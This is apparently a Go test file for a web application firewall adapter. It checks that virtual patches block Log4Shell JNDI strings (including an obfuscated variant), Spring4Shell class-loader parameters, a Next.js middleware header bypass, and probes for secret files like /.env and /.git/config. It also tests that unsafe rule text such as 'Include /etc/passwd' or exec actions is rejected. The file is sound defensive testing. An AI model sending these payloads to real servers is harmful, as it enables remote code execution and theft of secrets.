package coraza

import (
	"net/http/httptest"
	"net/url"
	"testing"

	"mogate/internal/model"
)

func TestBuiltinPatches(t *testing.T) {
	var a Adapter
	patches := model.DefaultPatches()
	if err := ValidatePatches(patches); err != nil {
		t.Fatal(err)
	}
	if err := a.ReloadPolicy(model.Policy{Coraza: config, Patches: patches}); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct{ path, header, id string }{
		{"/?q=" + url.QueryEscape("${jndi:ldap://example.invalid/a}"), "", "710001"},
		{"/?q=" + url.QueryEscape("${${lower:j}${upper:n}di:ldap://example.invalid}"), "", "710001"},
		{"/?class.module.classLoader.resources=x", "", "710002"},
		{"/", "x-middleware-subrequest", "710003"},
		{"/.env", "", "710004"}, {"/.git/config", "", "710004"}, {"/actuator/env", "", "710004"}, {"/phpinfo.php", "", "710004"},
		{"/setup/setupadministrator.action", "", "710005"},
	} {
		r := httptest.NewRequest("GET", tc.path, nil)
		if tc.header != "" {
			r.Header.Set(tc.header, "middleware")
		}
		v := a.Detect(site, r, client, nil)
		kind := "VirtualPatch"
		if tc.id == model.SensitiveFilePatchRule {
			kind = "Exposure"
		}
		if v.Action != "block" || v.RuleID != tc.id || v.AttackType != kind {
			t.Errorf("%s %s: %+v", tc.path, tc.header, v)
		}
	}
}

func TestPresetScope(t *testing.T) {
	var a Adapter
	presets := model.DefaultPresets()
	presets[0].Enabled = true
	presets[0].SiteID = "blog"
	if err := a.ReloadPolicy(model.Policy{Coraza: config, Presets: presets}); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct{ site, path, want string }{{"blog", "/wp-admin/post.php", ""}, {"blog", "/wp-admin/../private", "block"}, {"other", "/wp-admin/post.php", "block"}, {"blog", "/wp-admin-other", "block"}} {
		s := site
		s.ID = tc.site
		r := httptest.NewRequest("GET", tc.path+"?content="+url.QueryEscape("<iframe src=\"/video\"></iframe>"), nil)
		r.Header.Set("User-Agent", "browser")
		r.Header.Set("Accept", "*/*")
		if v := a.Detect(s, r, client, nil); v.Action != tc.want {
			t.Errorf("%v: %+v", tc, v)
		}
	}
}

func TestPatchValidation(t *testing.T) {
	for _, v := range []string{"", "Include /etc/passwd", `SecRule ARGS "@pmFromFile secrets" "id:123,deny"`, `SecRule ARGS "@rx [" "id:123,deny"`, `SecRule ARGS "@rx test" "id:123,ctl:ruleEngine=Off,deny"`, `SecRule ARGS "@rx test" "id:123,exec:'/bin/foo',deny"`} {
		if err := ValidatePatches([]model.VirtualPatch{{SecLang: v}}); err == nil {
			t.Errorf("accepted %s", v)
		}
	}
}
